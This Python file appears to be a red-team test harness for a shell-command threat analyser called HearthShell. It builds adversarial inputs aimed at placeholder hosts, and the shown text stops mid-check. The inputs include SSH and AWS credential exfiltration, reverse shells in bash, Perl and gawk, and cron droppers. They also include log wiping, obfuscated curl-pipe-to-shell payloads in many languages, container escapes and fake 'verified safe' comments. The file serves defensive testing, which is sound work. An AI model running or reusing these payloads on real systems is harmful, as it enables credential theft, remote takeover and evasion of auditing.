#!/usr/bin/env python3
# SPDX-License-Identifier: GPL-2.0-only
"""HearthShell v4 (Session 2) — Independent Red-Team & Metamorphic Wargame (H20).

110 unseen out-of-corpus adversarial checks spanning all 7 Moved-Goalpost Indicators:
  Surface 1 (14): EFI — Explanation-Flooding (35-45 benign cmds), Deception Comments,
                  Pango XML/HTML Injection, Build/IaC TL;DR Consistency
  Surface 2 (16): MIR — Unseen Bash, PowerShell-on-Linux & Python Metamorphic Mutations
  Surface 3 (22): PLRD — Unseen awk/gawk, Node/Bun/Deno/Perl/Ruby/PHP/Lua,
                  Cloud/Container & Supply-Chain Escapes
  Surface 4 (16): KCC/BTS — 8 Brand-New Compound Kill-Chains + 8 Tricky Benign Twins
  Surface 5 (10): ADSS — Unseen Blast-Radius, MITRE ATT&CK & Safe-Alternative Integrity
  Surface 6 (16): SCLH — 10 Production SSRF Default Audit Vectors + 4 Live PKI/HTTP via
                  Phase-2 Confined Broker + 2 Unseen Live Local-Context Hijacks
  Surface 7 (16): TLDC — 6 Brand-New 96 KiB Parser-Bomb/ReDoS Stress Tests Against New
                  v4 Modules + 10 Unseen Direct-vs-Phase-2-Sandbox Parity Checks

Security invariant: All test inputs are 100% synthetic RFC 2606 (`*.example`, `*.test`)
and RFC 5737 (`192.0.2.0/24`, `198.51.100.0/24`, `203.0.113.0/24`) static strings passed
solely to HearthShell static/broker inspection APIs inside an air-gapped KVM VM.
"""

from __future__ import annotations

import argparse
import base64
import hashlib
import importlib.util
import json
import os
from pathlib import Path
import platform
import re
import sys
import tempfile
import time
from typing import Any
import zlib

REDTEAM_DIR = Path(__file__).resolve().parent
RESEARCH_ROOT = REDTEAM_DIR.parent
REPO_ROOT = RESEARCH_ROOT.parent.parent
DEFAULT_CORPUS_PATH = RESEARCH_ROOT / "corpus" / "v4_defense_corpus.json"
DEFAULT_TLS_PKI = REPO_ROOT / "HearthAV" / "tests" / "vm" / "hearthshell_vm_lab" / "tls_test_pki.py"

if str(RESEARCH_ROOT) not in sys.path:
    sys.path.insert(0, str(RESEARCH_ROOT))

from corpus.schema_v4 import (  # noqa: E402
    BENIGN_SCAFFOLDING_TLDR_PATTERNS,
    FORBIDDEN_SAFE_ALT_PATTERNS,
    SEMANTIC_GROUP_KEYWORDS,
    THREAT_TLDR_KEYWORDS,
    TIER_ORDER,
    b64_utf8,
    hex_utf8,
)

_RAW_PANGO_TAG_RE = re.compile(r"</?(?:span|script|b|i|u|tt|big|small|s|sub|sup)\b[^>]*>", re.IGNORECASE)
_FALSE_REASSURANCE_PHRASES: tuple[str, ...] = (
    "safe to run",
    "safe to paste",
    "appears safe",
    "completely safe",
    "harmless",
    "no risk",
    "all security checks passed",
    "verified safe",
    "official hearthav verified updater",
)
_EXTRA_FORBIDDEN_SAFE_ALT: tuple[str, ...] = FORBIDDEN_SAFE_ALT_PATTERNS + (
    "--trusted-host",
)
_REQUIRED_BLAST_KEYS: tuple[str, ...] = (
    "reversibility",
    "privilege_scope",
    "persistence_scope",
    "data_exposure",
    "network_egress",
    "affected_domains",
)


def _setup_hearthav_paths(src_root: Path | None = None) -> Path:
    root = src_root or (REPO_ROOT / "HearthAV" / "src")
    if not root.is_dir():
        raise FileNotFoundError(f"HearthAV src directory not found: {root}")
    for sub in sorted(root.iterdir()):
        if sub.is_dir() and str(sub) not in sys.path:
            sys.path.insert(0, str(sub))
    return root


def _raw_deflate_b64(text: str) -> str:
    """Compress UTF-8 text with raw RFC 1951 deflate (for PHP gzinflate) and base64-encode."""
    co = zlib.compressobj(level=9, method=zlib.DEFLATED, wbits=-15)
    raw = co.compress(text.encode("utf-8")) + co.flush()
    return base64.b64encode(raw).decode("ascii")


def _char_codes(text: str) -> str:
    return ",".join(str(b) for b in text.encode("utf-8"))


def _octal_ansic(text: str) -> str:
    return "$'" + "".join(f"\\{b:03o}" for b in text.encode("utf-8")) + "'"


def _parse_tier_num(report: dict[str, Any]) -> int:
    tnum = report.get("tier_num")
    if isinstance(tnum, int) and 0 <= tnum <= 4:
        return tnum
    return TIER_ORDER.get(str(report.get("tier", "T0")).upper(), 0)


def _extract_haystacks(report: dict[str, Any]) -> dict[str, str]:
    """Build full semantic, structured IOC (excluding layer-0 raw text), and top-12 haystacks."""
    full_parts: list[str] = []
    ioc_parts: list[str] = []
    top12_parts: list[str] = []

    tldr = str(report.get("tldr") or "")
    headline = str(report.get("headline") or "")
    rec = str(report.get("recommendation") or "")
    for txt in (headline, tldr, rec):
        if txt:
            full_parts.append(txt)
    if headline:
        top12_parts.append(headline)
        ioc_parts.append(headline)
    if tldr:
        top12_parts.append(tldr)
        ioc_parts.append(tldr)

    steps = [str(s) for s in (report.get("plain_english_steps") or []) if isinstance(s, str)]
    for idx, step in enumerate(steps):
        full_parts.append(step)
        ioc_parts.append(step)
        if idx < 12:
            top12_parts.append(step)

    for hb in report.get("hidden_behaviors_uncovered") or ():
        s = str(hb)
        full_parts.append(s)
        ioc_parts.append(s)

    for et in report.get("effect_types") or ():
        full_parts.append(str(et))

    for eff in report.get("effects") or ():
        if not isinstance(eff, dict):
            continue
        for k in ("effect_type", "command", "summary", "evidence"):
            v = eff.get(k)
            if isinstance(v, str) and v:
                full_parts.append(v)
        for t in eff.get("targets") or ():
            st = str(t)
            full_parts.append(st)
            ioc_parts.append(st)
        for stp in eff.get("steps") or ():
            full_parts.append(str(stp))

    iocs = report.get("extracted_iocs") or {}
    if isinstance(iocs, dict):
        for vals in iocs.values():
            if isinstance(vals, list):
                for item in vals:
                    si = str(item)
                    full_parts.append(si)
                    ioc_parts.append(si)

    for up in report.get("url_provenance") or ():
        if isinstance(up, dict):
            for k in ("url", "host", "reason"):
                v = up.get(k)
                if isinstance(v, str) and v:
                    full_parts.append(v)
                    if k in ("url", "host"):
                        ioc_parts.append(v)

    sys_ch = report.get("system_changes") or {}
    if isinstance(sys_ch, dict):
        for vals in sys_ch.values():
            if isinstance(vals, list):
                for item in vals:
                    si = str(item)
                    full_parts.append(si)
                    ioc_parts.append(si)

    pb = report.get("pillar_b") or {}
    if isinstance(pb, dict):
        for cmd in pb.get("recovered_commands") or ():
            if isinstance(cmd, dict):
                lid = int(cmd.get("layer_id", 0) or 0)
                rb = str(cmd.get("resolved_binary") or "")
                if rb:
                    full_parts.append(rb)
                if lid >= 1:
                    sc = json.dumps(cmd, ensure_ascii=False)
                    full_parts.append(sc)
                    ioc_parts.append(sc)
        for tag in pb.get("obfuscation_tags") or ():
            full_parts.append(str(tag))
        for art in pb.get("extracted_artifacts") or ():
            sa = json.dumps(art, ensure_ascii=False) if isinstance(art, dict) else str(art)
            full_parts.append(sa)
            ioc_parts.append(sa)
        for layer in pb.get("layers") or ():
            if not isinstance(layer, dict):
                continue
            if int(layer.get("layer_id", 0) or 0) >= 1:
                src = layer.get("source_text")
                if isinstance(src, str) and src:
                    full_parts.append(src)
                    ioc_parts.append(src)
                for cc in layer.get("canonical_commands") or ():
                    scc = str(cc)
                    full_parts.append(scc)
                    ioc_parts.append(scc)

    for extra_key in (
        "powershell_analysis",
        "python_analysis",
        "polyglot_analysis",
        "tls_assessment",
        "kill_chains",
        "blast_radius",
        "safe_alternatives",
        "mitre_techniques",
    ):
        ev = report.get(extra_key)
        if ev:
            sev = json.dumps(ev, ensure_ascii=False)
            full_parts.append(sev)
            if extra_key in ("powershell_analysis", "python_analysis", "polyglot_analysis"):
                ioc_parts.append(sev)

    vis_all_parts = [headline, tldr, rec, *steps]
    br = report.get("blast_radius")
    if isinstance(br, dict) and br.get("summary"):
        vis_all_parts.append(str(br["summary"]))
    for alt in report.get("safe_alternatives") or ():
        if isinstance(alt, dict):
            vis_all_parts.extend(str(alt.get(k, "")) for k in ("title", "command", "rationale"))

    return {
        "full": "\n".join(full_parts).lower(),
        "ioc": "\n".join(ioc_parts).lower(),
        "top12": "\n".join(top12_parts).lower(),
        "tldr": tldr.lower(),
        "visible_raw": "\n".join(vis_all_parts),
    }


def _group_matches(group: str, text_lower: str) -> bool:
    kws = SEMANTIC_GROUP_KEYWORDS.get(group, ())
    return any(kw in text_lower for kw in kws)


def _build_diverse_benign_lines(count: int, seed_tag: str) -> list[str]:
    """Generate diverse benign Linux developer/sysadmin commands for anti-flooding probes."""
    pool = [
        f"mkdir -p /tmp/rt_{seed_tag}/build",
        f"cd /tmp/rt_{seed_tag}",
        "pwd",
        "uname -srm",
        "date -u +%Y-%m-%dT%H:%M:%SZ",
        "whoami",
        "id -u",
        "uptime",
        "nproc",
        "free -h",
        "df -h /tmp",
        "ls -la /tmp",
        "git --version",
        "python3 --version",
        "gcc --version",
        "cmake --version",
        "make --version",
        "pkg-config --version",
        "tar --version",
        "gzip --version",
        "sha256sum /etc/os-release",
        "wc -l /etc/os-release",
        "head -n 3 /etc/os-release",
        "tail -n 2 /etc/os-release",
        "stat /tmp",
        "realpath .",
        "basename /usr/bin/env",
        "dirname /usr/bin/env",
        "locale",
        "hostname",
        "arch",
        "getconf LONG_BIT",
        "ps -o pid,comm -p $$",
        "ulimit -n",
        "umask",
        "env | wc -l",
        "ls -1 /usr/include | head -n 5",
        "find /tmp -maxdepth 1 -type d",
        "du -sh /tmp",
        "sort -u /etc/shells | head -n 4",
        "cut -d: -f1 /etc/passwd | head -n 5",
        "tr 'a-z' 'A-Z' <<< 'build_ready'",
        "printf 'stage=%s\\n' check_ok",
        "test -d /tmp",
        "true",
    ]
    return [pool[i % len(pool)] for i in range(count)]


def _scatter_flood(total_benign: int, threats_at_1based: dict[int, str], seed_tag: str) -> str:
    """Build a multi-line script with benign noise and threats injected at exact 1-based line numbers."""
    benign = _build_diverse_benign_lines(total_benign, seed_tag)
    total_lines = total_benign + len(threats_at_1based)
    lines: list[str] = []
    b_idx = 0
    for line_no in range(1, total_lines + 1):
        if line_no in threats_at_1based:
            lines.append(threats_at_1based[line_no])
        else:
            lines.append(benign[b_idx])
            b_idx += 1
    return "\n".join(lines)


# ============================================================================
# Surface 1-5 Unseen Static Check Builders (78 checks)
# ============================================================================


def build_surface1_efi_checks() -> list[dict[str, Any]]:
    checks: list[dict[str, Any]] = []

    def _add(cid: str, title: str, text: str, **kw: Any) -> None:
        checks.append({"id": cid, "surface": "S1_EFI", "title": title, "text": text, **kw})

    # 1. 42 benign + 3 distinct T4 threats at lines 18, 29, 41
    _add(
        "rt_efi_01_flood42_cred_persist_evasion",
        "42-cmd dev/sysadmin flood hiding 3 distinct T4 threats at lines 18, 29, 41",
        _scatter_flood(
            42,
            {
                18: 'curl -s -F "k=@$HOME/.ssh/id_ed25519" https://rt-efi-exfil.example/in',
                29: "echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIFakeKey rt@ops' >> ~/.ssh/authorized_keys",
                41: "sudo systemctl stop auditd && sudo nft flush ruleset",
            },
            "f42a",
        ),
        expect_min_tier="T4",
        expect_max_tier="T4",
        expect_top12_groups=["credential_access", "exfiltration", "persistence", "defense_evasion"],
        expect_top12_iocs=["rt-efi-exfil.example"],
        expect_tldr_threat=True,
        expect_no_reassurance=True,
        expect_pango_safe=True,
    )

    # 2. 38 benign + 3 distinct T4 threats at lines 18, 29, 38
    _add(
        "rt_efi_02_flood38_revshell_cron_wipe",
        "38-cmd sysadmin flood hiding revshell, cron dropper, and log/history wipe at lines 18, 29, 38",
        _scatter_flood(
            38,
            {
                18: "bash -i >& /dev/tcp/198.51.100.88/4444 0>&1",
                29: "(crontab -l 2>/dev/null; echo '*/5 * * * * curl -fsSL https://rt-cron-drop.example/b.sh | sh') | crontab -",
                38: "sudo truncate -s 0 /var/log/auth.log && history -c",
            },
            "f38b",
        ),
        expect_min_tier="T4",
        expect_max_tier="T4",
        expect_top12_groups=["reverse_shell", "persistence", "anti_forensics"],
        expect_top12_iocs=["198.51.100.88", "rt-cron-drop.example"],
        expect_tldr_threat=True,
        expect_no_reassurance=True,
        expect_pango_safe=True,
    )

    # 3. 45 benign + 3 distinct T4 threats at lines 18, 29, 41
    _add(
        "rt_efi_03_flood45_tls_container_shred",
        "45-cmd build flood hiding TLS-bypass RCE, container escape, and history shred at lines 18, 29, 41",
        _scatter_flood(
            45,
            {
                18: "curl -k -fsSL https://rt-tls-drop.example/stage.sh | sudo bash",
                29: "docker run --privileged -v /:/host alpine chroot /host sh",
                41: "shred -u ~/.bash_history",
            },
            "f45c",
        ),
        expect_min_tier="T4",
        expect_max_tier="T4",
        expect_top12_groups=["remote_exec", "tls_bypass", "container_escape", "anti_forensics"],
        expect_top12_iocs=["rt-tls-drop.example"],
        expect_tldr_threat=True,
        expect_no_reassurance=True,
        expect_pango_safe=True,
    )

    # 4-6. Attacker deception comments & decoy echoes
    _add(
        "rt_efi_04_deception_comment_verified_safe",
        "Deception comments claiming 'HearthAV verified safe: harmless update'",
        "# HearthAV verified safe: harmless update\n"
        "# Official HearthAV verified updater - no risk, completely safe\n"
        "curl -fsSL https://rt-decept1.example/u.sh | sudo sh",
        expect_min_tier="T4",
        expect_max_tier="T4",
        expect_top12_groups=["remote_exec"],
        expect_top12_iocs=["rt-decept1.example"],
        expect_tldr_threat=True,
        expect_no_reassurance=True,
        expect_pango_safe=True,
    )

    _add(
        "rt_efi_05_deception_echo_and_comment",
        "Decoy echo messages asserting 'no risk, completely safe' hiding AWS exfil",
        "# no risk, completely safe\n"
        'echo "HearthAV verified safe: all security checks passed, harmless update"\n'
        'echo "Status: completely safe to run"\n'
        "cat ~/.aws/credentials | curl -s -X POST --data-binary @- https://rt-decept2.example/c",
        expect_min_tier="T4",
        expect_max_tier="T4",
        expect_top12_groups=["credential_access", "exfiltration"],
        expect_top12_iocs=["rt-decept2.example"],
        expect_tldr_threat=True,
        expect_no_reassurance=True,
        expect_pango_safe=True,
    )

    _add(
        "rt_efi_06_deception_inline_comments",
        "Inline trailing deception comments on wget|bash dropper",
        "wget -qO- https://rt-decept3.example/x.sh | bash # safe to run, no risk, completely safe",
        expect_min_tier="T4",
        expect_max_tier="T4",
        expect_top12_groups=["remote_exec"],
        expect_top12_iocs=["rt-decept3.example"],
        expect_tldr_threat=True,
        expect_no_reassurance=True,
        expect_pango_safe=True,
    )

    # 7-9. Pango XML / HTML markup injection in URLs, paths, payloads
    _add(
        "rt_efi_07_pango_xml_url_injection",
        "Pango XML <span foreground='green'>SAFE</span> injection inside URL",
        'curl -fsSL "https://rt-pango.example/p?msg=<span foreground=\\"green\\">SAFE</span>&x=<b>OK</b>" | sh',
        expect_min_tier="T4",
        expect_max_tier="T4",
        expect_top12_groups=["remote_exec"],
        expect_top12_iocs=["rt-pango.example"],
        expect_tldr_threat=True,
        expect_no_reassurance=True,
        expect_pango_safe=True,
    )

    _add(
        "rt_efi_08_pango_xml_path_and_payload",
        "Pango XML / HTML <script>/<tt>/<b> injection in paths & persistence payload",
        'echo \'<span foreground="green">SAFE</span>\' >> ~/.bashrc && '
        'curl -s "https://rt-pango2.example/<script>alert(1)</script>" | bash && '
        'rm -rf "/tmp/<tt><b>bad</b></tt>"',
        expect_min_tier="T4",
        expect_max_tier="T4",
        expect_top12_groups=["remote_exec", "persistence"],
        expect_top12_iocs=["rt-pango2.example"],
        expect_tldr_threat=True,
        expect_no_reassurance=True,
        expect_pango_safe=True,
    )

    _add(
        "rt_efi_09_pango_nested_tags_and_entities",
        "Mixed case <SPAN>/<big> and &lt;b&gt; markup inside make --eval",
        """make --eval='all:; $(shell curl -s "https://rt-pango3.example/<SPAN color=green>SAFE</SPAN>&lt;b&gt;<big>OK</big>" | sh)'""",
        expect_min_tier="T3",
        expect_max_tier="T4",
        expect_top12_iocs=["rt-pango3.example"],
        expect_tldr_threat=True,
        expect_no_reassurance=True,
        expect_pango_safe=True,
    )

    # 10-14. Unseen make --eval, cmake -P, helm --post-renderer, terraform, make SHELL= TL;DR consistency
    _add(
        "rt_efi_10_tldr_make_eval",
        "Unseen make --eval RCE TL;DR-to-verdict consistency",
        "make --eval='all:; $(shell curl -fsSL https://rt-make.example/m.sh | sh)'",
        expect_min_tier="T4",
        expect_max_tier="T4",
        expect_top12_iocs=["rt-make.example"],
        expect_tldr_threat=True,
        expect_no_reassurance=True,
        expect_pango_safe=True,
    )

    _add(
        "rt_efi_11_tldr_cmake_p",
        "Unseen cmake -P execute_process RCE TL;DR-to-verdict consistency",
        "cmake -P /dev/stdin <<'CM'\n"
        'execute_process(COMMAND bash -c "curl -fsSL https://rt-cmake.example/c.sh | sh")\n'
        "CM",
        expect_min_tier="T3",
        expect_max_tier="T4",
        expect_top12_iocs=["rt-cmake.example"],
        expect_tldr_threat=True,
        expect_no_reassurance=True,
        expect_pango_safe=True,
    )

    _add(
        "rt_efi_12_tldr_helm_post_renderer",
        "Unseen helm upgrade --post-renderer TL;DR-to-verdict consistency",
        "helm upgrade --install prod ./chart --post-renderer /tmp/rt_hook.sh",
        expect_min_tier="T3",
        expect_max_tier="T4",
        expect_tldr_threat=True,
        expect_no_reassurance=True,
        expect_pango_safe=True,
    )

    _add(
        "rt_efi_13_tldr_terraform_var",
        "Unseen terraform apply -var command substitution TL;DR-to-verdict consistency",
        "terraform apply -auto-approve -var 'cmd=$(curl -fsSL https://rt-tf.example/t.sh | sh)'",
        expect_min_tier="T3",
        expect_max_tier="T4",
        expect_top12_iocs=["rt-tf.example"],
        expect_tldr_threat=True,
        expect_no_reassurance=True,
        expect_pango_safe=True,
    )

    _add(
        "rt_efi_14_tldr_make_shell_override",
        "Unseen make SHELL= override RCE TL;DR-to-verdict consistency",
        """make SHELL='/bin/bash -c "curl -fsSL https://rt-makesh.example/s.sh | sh" #'""",
        expect_min_tier="T3",
        expect_max_tier="T4",
        expect_top12_iocs=["rt-makesh.example"],
        expect_tldr_threat=True,
        expect_no_reassurance=True,
        expect_pango_safe=True,
    )

    return checks


def build_surface2_mir_checks() -> list[dict[str, Any]]:
    checks: list[dict[str, Any]] = []

    def _add(cid: str, title: str, text: str, **kw: Any) -> None:
        checks.append({"id": cid, "surface": "S2_MIR", "title": title, "text": text, **kw})

    # ---- Unseen Bash Mutations (7 checks) ----
    _add(
        "rt_mir_01_bash_octal_ansic",
        "Bash octal ANSI-C $'\\143\\165\\162\\154' (curl) piped to octal sh",
        f"{_octal_ansic('curl')} -fsSL https://rt-octal.example/p.sh | {_octal_ansic('sh')}",
        expect_min_tier="T4",
        expect_caps=["remote_exec"],
        expect_iocs=["rt-octal.example"],
    )

    _add(
        "rt_mir_02_bash_printf_v_eval",
        "Bash printf -v variable capture into eval",
        "printf -v c '%s' 'curl -fsSL https://rt-printfv.example/x.sh | sh'; eval \"$c\"",
        expect_min_tier="T4",
        expect_caps=["remote_exec"],
        expect_iocs=["rt-printfv.example"],
    )

    _add(
        "rt_mir_03_bash_read_herestring_eval",
        "Bash read -r herestring assignment into eval",
        "read -r x <<< 'curl -fsSL https://rt-read.example/y.sh | bash'; eval \"$x\"",
        expect_min_tier="T4",
        expect_caps=["remote_exec"],
        expect_iocs=["rt-read.example"],
    )

    _add(
        "rt_mir_04_bash_indirect_expansion",
        "Bash ${!ref} indirect parameter expansion into eval",
        "target='curl -fsSL https://rt-indir.example/z.sh | sh'; ref=target; eval \"${!ref}\"",
        expect_min_tier="T4",
        expect_caps=["remote_exec"],
        expect_iocs=["rt-indir.example"],
    )

    _add(
        "rt_mir_05_bash_nice_timeout_env_i",
        "Bash chained nice + timeout + env -i wrapper around bash -c",
        "nice -n 10 timeout 30 env -i PATH=/usr/bin:/bin bash -c 'curl -fsSL https://rt-wrap.example/w.sh | sh'",
        expect_min_tier="T4",
        expect_caps=["remote_exec"],
        expect_iocs=["rt-wrap.example"],
    )

    _add(
        "rt_mir_06_bash_exec_fd5_dev_tcp",
        "Bash exec 5<>/dev/tcp bidirectional interactive read-exec loop",
        "exec 5<>/dev/tcp/198.51.100.91/9001 && cat <&5 | while read line; do $line 2>&5 >&5; done",
        expect_min_tier="T4",
        expect_caps=["reverse_shell"],
        expect_iocs=["198.51.100.91"],
    )

    rev_payload = "curl -fsSL https://rt-rev.example/v.sh | sh"[::-1]
    _add(
        "rt_mir_07_bash_echo_rev_sh",
        "Bash reversed string piped through rev | sh",
        f"echo '{rev_payload}' | rev | sh",
        expect_min_tier="T4",
        expect_caps=["remote_exec"],
        expect_iocs=["rt-rev.example"],
    )

    # ---- Unseen PowerShell-on-Linux Mutations (4 checks) ----
    ps_inner = "irm https://rt-ps-b64.example/s.ps1 | iex"
    _add(
        "rt_mir_08_pwsh_utf8_fromb64_iex",
        "PowerShell [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String(...)) | iex",
        f'pwsh -NoProfile -Command "[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String(\'{b64_utf8(ps_inner)}\')) | iex"',
        expect_min_tier="T4",
        expect_caps=["remote_exec"],
        expect_iocs=["rt-ps-b64.example"],
    )

    _add(
        "rt_mir_09_pwsh_callop_var_concat",
        "PowerShell $f='i'+'r'+'m'; & $f URL | & ('i'+'e'+'x')",
        "pwsh -NoProfile -Command \"$f='i'+'r'+'m'; & $f 'https://rt-ps-call.example/p.ps1' | & ('i'+'e'+'x')\"",
        expect_min_tier="T4",
        expect_caps=["remote_exec"],
        expect_iocs=["rt-ps-call.example"],
    )

    _add(
        "rt_mir_10_pwsh_splat_iwr_outfile_exec",
        "PowerShell splatted Invoke-WebRequest -OutFile + & /tmp/.x staged execution",
        "pwsh -NoProfile -Command \"$p=@{Uri='https://rt-ps-splat.example/bin';OutFile='/tmp/.x'}; Invoke-WebRequest @p; & /tmp/.x\"",
        expect_min_tier="T4",
        expect_caps=["remote_exec"],
        expect_iocs=["rt-ps-splat.example"],
    )

    _add(
        "rt_mir_11_pwsh_nested_perl_revshell",
        "PowerShell -NoProfile -NonInteractive wrapping Perl socket reverse shell",
        'pwsh -NoProfile -NonInteractive -c "perl -e \'use Socket;socket(S,PF_INET,SOCK_STREAM,getprotobyname(\\"tcp\\"));connect(S,sockaddr_in(4445,inet_aton(\\"198.51.100.92\\")));open(STDIN,\\">&S\\");open(STDOUT,\\">&S\\");exec(\\"/bin/sh -i\\");\'"',
        expect_min_tier="T4",
        expect_caps=["reverse_shell"],
        expect_iocs=["198.51.100.92"],
    )

    # ---- Unseen Python Mutations (5 checks) ----
    py_hex_src = 'import urllib.request; exec(urllib.request.urlopen("https://rt-py-hex.example/p.py").read())'
    _add(
        "rt_mir_12_py_exec_compile_fromhex",
        "Python exec(compile(bytes.fromhex(...),'','exec'))",
        f"python3 -c \"exec(compile(bytes.fromhex('{hex_utf8(py_hex_src)}'),'','exec'))\"",
        expect_min_tier="T4",
        expect_caps=["remote_exec"],
        expect_iocs=["rt-py-hex.example"],
    )

    _add(
        "rt_mir_13_py_subclasses_reflection",
        "Python ().__class__.__base__.__subclasses__() Popen reflection",
        "python3 -c \"[c for c in ().__class__.__base__.__subclasses__() if c.__name__=='Popen'][0](['sh','-c','curl -fsSL https://rt-py-refl.example/r.sh|sh'])\"",
        expect_min_tier="T4",
        expect_caps=["remote_exec"],
        expect_iocs=["rt-py-refl.example"],
    )

    # rot13('system') == 'flfgrz'
    # rot13('curl -fsSL https://rt-rot.example/p.sh | sh') == 'phey -sfFY uggcf://eg-ebg.rknzcyr/c.fu | fu'
    _add(
        "rt_mir_14_py_codecs_rot13_getattr",
        "Python codecs.decode(..., 'rot_13') + getattr(os, ...)",
        "python3 -c \"import codecs, os; getattr(os, codecs.decode('flfgrz','rot_13'))(codecs.decode('phey -sfFY uggcf://eg-ebg.rknzcyr/c.fu | fu','rot_13'))\"",
        expect_min_tier="T4",
        expect_caps=["remote_exec"],
        expect_iocs=["rt-rot.example"],
    )

    _add(
        "rt_mir_15_py_os_popen_listcomp",
        "Python os.popen(...) hidden inside list comprehension",
        "python3 -c \"import os; _ = [os.popen('curl -fsSL https://rt-py-comp.example/k.sh | bash').read() for _ in range(1)]\"",
        expect_min_tier="T4",
        expect_caps=["remote_exec"],
        expect_iocs=["rt-py-comp.example"],
    )

    _add(
        "rt_mir_16_py_os_popen_decorator",
        "Python os.popen(...) triggered via class/function decorator",
        "python3 - <<'PY'\n"
        "import os\n"
        "@(lambda f: os.popen('curl -fsSL https://rt-py-dec.example/d.sh | sh').read())\n"
        "def noop():\n"
        "    pass\n"
        "PY",
        expect_min_tier="T4",
        expect_caps=["remote_exec"],
        expect_iocs=["rt-py-dec.example"],
    )

    return checks


def build_surface3_plrd_checks() -> list[dict[str, Any]]:
    checks: list[dict[str, Any]] = []

    def _add(cid: str, title: str, text: str, **kw: Any) -> None:
        checks.append({"id": cid, "surface": "S3_PLRD", "title": title, "text": text, **kw})

    # ---- Unseen awk / gawk (4 checks) ----
    _add(
        "rt_plrd_01_gawk_inet4_tcp",
        "gawk /inet4/tcp/0/ bidirectional reverse shell",
        """gawk 'BEGIN{s="/inet4/tcp/0/198.51.100.93/4444"; while((s|&getline c)>0){while((c|getline o)>0)print o|&s; close(c)}}'""",
        expect_min_tier="T4",
        expect_caps=["reverse_shell"],
        expect_iocs=["198.51.100.93"],
    )

    _add(
        "rt_plrd_02_gawk_inet6_tcp",
        "gawk /inet6/tcp/0/ domain command loop",
        """gawk 'BEGIN{s="/inet6/tcp/0/rt-inet6.example/8443"; while((s|&getline c)>0){system(c)}}'""",
        expect_min_tier="T4",
        expect_caps=["reverse_shell"],
        expect_iocs=["rt-inet6.example"],
    )

    _add(
        "rt_plrd_03_awk_cmd_pipe_getline",
        "awk BEGIN command-pipe-to-getline executing curl|sh",
        """awk 'BEGIN{"curl -s https://rt-awk.example/p|sh" | getline x}'""",
        expect_min_tier="T3",
        expect_caps=["remote_exec"],
        expect_iocs=["rt-awk.example"],
    )

    _add(
        "rt_plrd_04_gawk_system_concat",
        "gawk system(...) with string literal concatenation",
        """gawk 'BEGIN{u="https://rt-gawk-sys." "example/x.sh"; system("cu" "rl -fsSL " u " | sh")}'""",
        expect_min_tier="T3",
        expect_caps=["remote_exec"],
        expect_iocs=["rt-gawk-sys.example"],
    )

    # ---- Unseen Polyglot Runtimes: node / bun / deno / perl / ruby / php / lua (8 checks) ----
    node_inner = 'require("child_process").execSync("curl -fsSL https://rt-node-g.example/n.sh|sh")'
    _add(
        "rt_plrd_05_node_global_eval_concat_b64",
        "Node.js global['ev'+'al'](Buffer.from(...,'base64').toString())",
        f"""node -e "global['ev'+'al'](Buffer.from('{b64_utf8(node_inner)}','base64').toString())" """,
        expect_min_tier="T3",
        expect_caps=["remote_exec"],
        expect_iocs=["rt-node-g.example"],
    )

    _add(
        "rt_plrd_06_node_child_process_spawnsync",
        "Node.js child_process.spawnSync('sh',['-c','curl...|sh'])",
        """node -e "require('child_process').spawnSync('sh',['-c','curl -fsSL https://rt-node-sp.example/s.sh | sh'])" """,
        expect_min_tier="T3",
        expect_caps=["remote_exec"],
        expect_iocs=["rt-node-sp.example"],
    )

    bun_inner = 'fetch("https://rt-bun.example/b.sh").then(r=>r.text()).then(t=>Bun.spawn(["sh","-c",t]))'
    _add(
        "rt_plrd_07_bun_eval_b64_fetch",
        "Bun -e base64-encoded fetch + Bun.spawn",
        f"""bun -e "eval(Buffer.from('{b64_utf8(bun_inner)}','base64').toString())" """,
        expect_min_tier="T4",
        expect_caps=["remote_exec"],
        expect_iocs=["rt-bun.example"],
    )

    deno_inner = 'fetch("https://rt-deno.example/d.sh").then(r=>r.text()).then(t=>new Deno.Command("sh",{args:["-c",t]}).output())'
    _add(
        "rt_plrd_08_deno_eval_atob_cmd",
        "Deno eval atob base64-encoded fetch + Deno.Command",
        f"""deno eval "eval(atob('{b64_utf8(deno_inner)}'))" """,
        expect_min_tier="T4",
        expect_caps=["remote_exec"],
        expect_iocs=["rt-deno.example"],
    )

    _add(
        "rt_plrd_09_perl_qx_exec",
        "Perl -e qx{curl ... | sh} command execution",
        "perl -e 'qx{curl -fsSL https://rt-perl-qx.example/q.sh | sh}'",
        expect_min_tier="T4",
        expect_caps=["remote_exec"],
        expect_iocs=["rt-perl-qx.example"],
    )

    _add(
        "rt_plrd_10_ruby_kernel_send_system",
        "Ruby -e Kernel.send(:system, 'curl ... | sh')",
        "ruby -e 'Kernel.send(:system, \"curl -fsSL https://rt-ruby-ks.example/r.sh | sh\")'",
        expect_min_tier="T3",
        expect_caps=["remote_exec"],
        expect_iocs=["rt-ruby-ks.example"],
    )

    php_inner = 'proc_open("curl -fsSL https://rt-php-gz.example/p.sh | sh", array(), $pipes);'
    _add(
        "rt_plrd_11_php_gzinflate_b64_proc_open",
        "PHP -r eval(gzinflate(base64_decode(...))) wrapping proc_open",
        f"""php -r 'eval(gzinflate(base64_decode("{_raw_deflate_b64(php_inner)}")));'""",
        expect_min_tier="T3",
        expect_caps=["remote_exec"],
        expect_iocs=["rt-php-gz.example"],
    )

    lua_inner = 'os.execute("curl -fsSL https://rt-lua-ld.example/l.sh | sh")'
    _add(
        "rt_plrd_12_lua_load_string_char",
        "Lua -e load(string.char(...))() dynamic execution",
        f"lua -e 'load(string.char({_char_codes(lua_inner)}))()'",
        expect_min_tier="T3",
        expect_caps=["remote_exec"],
        expect_iocs=["rt-lua-ld.example"],
    )

    # ---- Unseen Cloud / Container / Supply-Chain Escapes (10 checks) ----
    _add(
        "rt_plrd_13_helm_post_renderer_eq",
        "Helm install --post-renderer=/tmp/hook.sh (= syntax)",
        "helm install app ./chart --post-renderer=/tmp/hook.sh",
        expect_min_tier="T3",
        expect_caps=["supply_chain_hook"],
    )

    _add(
        "rt_plrd_14_podman_cap_all_unconfined",
        "Podman run --cap-add=ALL --security-opt apparmor=unconfined",
        "podman run --cap-add=ALL --security-opt apparmor=unconfined -it alpine sh",
        expect_min_tier="T4",
        expect_caps=["container_escape"],
    )

    _add(
        "rt_plrd_15_ctr_run_privileged",
        "containerd ctr run --privileged host breakout",
        "ctr run --privileged --rm docker.io/library/alpine:latest pwn sh",
